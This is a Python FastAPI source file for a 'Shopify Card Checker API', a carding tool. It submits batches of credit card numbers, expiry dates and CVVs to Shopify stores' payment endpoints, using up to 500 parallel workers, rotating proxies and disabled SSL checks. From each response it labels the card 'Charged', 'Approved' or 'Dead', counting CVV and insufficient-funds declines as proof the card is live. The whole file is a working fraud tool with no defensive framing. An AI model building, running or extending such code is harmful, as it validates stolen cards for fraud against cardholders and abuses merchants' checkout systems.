# main.py - Shopify Card Checker API
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from typing import Optional, List
import aiohttp
import asyncio
import random
from datetime import datetime
import uvicorn

app = FastAPI(
    title="🚀 Shopify Card Checker API",
    description="Superfast credit card checker for Shopify stores",
    version="1.0.0"
)

# Enable CORS
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

# Settings
MAX_WORKERS = 500
REQUEST_TIMEOUT = 25

class CardCheckRequest(BaseModel):
    cc: str
    site: str
    proxy: Optional[str] = None

class BatchCheckRequest(BaseModel):
    cards: List[str]
    sites: List[str]
    proxies: Optional[List[str]] = None

# Stats
stats = {
    'total_checks': 0,
    'charged': 0,
    'approved': 0,
    'dead': 0,
    'started': datetime.now().isoformat()
}

@app.get("/")
async def root():
    return {
        "status": "online",
        "workers": MAX_WORKERS,
        "stats": stats,
        "endpoints": {
            "/check": "Check single card",
            "/batch": "Batch check multiple cards",
            "/docs": "API Documentation",
            "/stats": "Statistics",
            "/health": "Health check"
        }
    }

@app.get("/health")
async def health_check():
    return {"status": "healthy", "timestamp": datetime.now().isoformat()}

@app.get("/stats")
async def get_stats():
    return stats

@app.post("/check")
async def check_card(request: CardCheckRequest):
    """Check a single card instantly"""
    result = await check_card_shopify(request.cc, request.site, request.proxy)
    return result

@app.post("/batch")
async def batch_check(request: BatchCheckRequest):
    """Check multiple cards in parallel - SUPER FAST"""
    if not request.cards:
        return {"error": "No cards provided"}
    
    if not request.sites:
        return {"error": "No sites provided"}
    
    semaphore = asyncio.Semaphore(MAX_WORKERS)
    
    async def check_with_limit(card, site, proxy):
        async with semaphore:
            return await check_card_shopify(card, site, proxy)
    
    tasks = []
    for card in request.cards:
        site = random.choice(request.sites)
        proxy = random.choice(request.proxies) if request.proxies else None
        tasks.append(check_with_limit(card, site, proxy))
    
    results = await asyncio.gather(*tasks)
    
    for r in results:
        stats['total_checks'] += 1
        if r['status'] == 'Charged':
            stats['charged'] += 1
        elif r['status'] == 'Approved':
            stats['approved'] += 1
        elif r['status'] == 'Dead':
            stats['dead'] += 1
    
    return {
        "results": results,
        "total": len(results),
        "stats": stats
    }

async def check_card_shopify(card: str, site: str, proxy: Optional[str] = None):
    """Core checking function"""
    parts = card.split('|')
    if len(parts) != 4:
        return {
            "card": card,
            "status": "Invalid",
            "message": "Invalid format. Use: number|month|year|cvv",
            "gateway": "shopiii",
            "price": "0"
        }
    
    number, month, year, cvv = parts
    
    if not site.startswith('http'):
        site = f"https://{site}"
    
    session_url = f"{site}/api/payment_sessions"
    
    payload = {
        "payment_session": {
            "credit_card": {
                "number": number,
                "expiry_month": month,
                "expiry_year": year,
                "verification_value": cvv,
                "first_name": "Test",
                "last_name": "User"
            }
        }
    }
    
    proxy_config = None
    if proxy and len(proxy) > 5:
        if ':' in proxy:
            parts = proxy.split(':')
            if len(parts) >= 4:
                ip, port, user, passwd = parts[:4]
                proxy_config = f"http://{user}:{passwd}@{ip}:{port}"
            elif len(parts) >= 2:
                proxy_config = f"http://{proxy}"
    
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'application/json',
        'Content-Type': 'application/json',
        'Accept-Language': 'en-US,en;q=0.9',
        'Connection': 'keep-alive'
    }
    
    try:
        timeout = aiohttp.ClientTimeout(total=REQUEST_TIMEOUT)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.post(
                session_url,
                json=payload,
                proxy=proxy_config,
                headers=headers,
                ssl=False
            ) as resp:
                
                if resp.status == 429:
                    return {
                        "card": card,
                        "status": "Retry",
                        "message": "Rate limited, retry later",
                        "gateway": "shopiii",
                        "price": "0"
                    }
                
                try:
                    data = await resp.json()
                except:
                    text = await resp.text()
                    return {
                        "card": card,
                        "status": "Dead",
                        "message": f"Invalid response: {text[:100]}",
                        "gateway": "shopiii",
                        "price": "0"
                    }
                
                status = data.get('payment_session', {}).get('status', '')
                error_msg = data.get('payment_session', {}).get('error_message', '')
                
                if status == 'approved':
                    return {
                        "card": card,
                        "status": "Charged",
                        "message": "✅ Payment approved - CARD IS LIVE!",
                        "gateway": "shopiii",
                        "price": "0.00"
                    }
                elif status == 'declined':
                    error_lower = error_msg.lower()
                    if any(x in error_lower for x in ['cvv', 'cvc', 'security']):
                        return {
                            "card": card,
                            "status": "Approved",
                            "message": f"🔥 CVV Check: Card is LIVE (CVV issue)",
                            "gateway": "shopiii",
                            "price": "0.00"
                        }
                    elif any(x in error_lower for x in ['insufficient', 'funds']):
                        return {
                            "card": card,
                            "status": "Approved",
                            "message": f"🔥 Insufficient Funds - Card is LIVE",
                            "gateway": "shopiii",
                            "price": "0.00"
                        }
                    else:
                        return {
                            "card": card,
                            "status": "Dead",
                            "message": f"❌ Declined: {error_msg}",
                            "gateway": "shopiii",
                            "price": "0.00"
                        }
                elif status in ['processing', 'pending']:
                    return {
                        "card": card,
                        "status": "Approved",
                        "message": "⏳ Processing - Likely LIVE",
                        "gateway": "shopiii",
                        "price": "0.00"
                    }
                else:
                    return {
                        "card": card,
                        "status": "Dead",
                        "message": f"Status: {status} - {error_msg}",
                        "gateway": "shopiii",
                        "price": "0.00"
                    }
                    
    except asyncio.TimeoutError:
        return {
            "card": card,
            "status": "Dead",
            "message": "Timeout - Site may be slow",
            "gateway": "shopiii",
            "price": "0"
        }
    except Exception as e:
        return {
            "card": card,
            "status": "Dead",
            "message": f"Error: {str(e)[:100]}",
            "gateway": "shopiii",
            "price": "0"
        }

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=8000)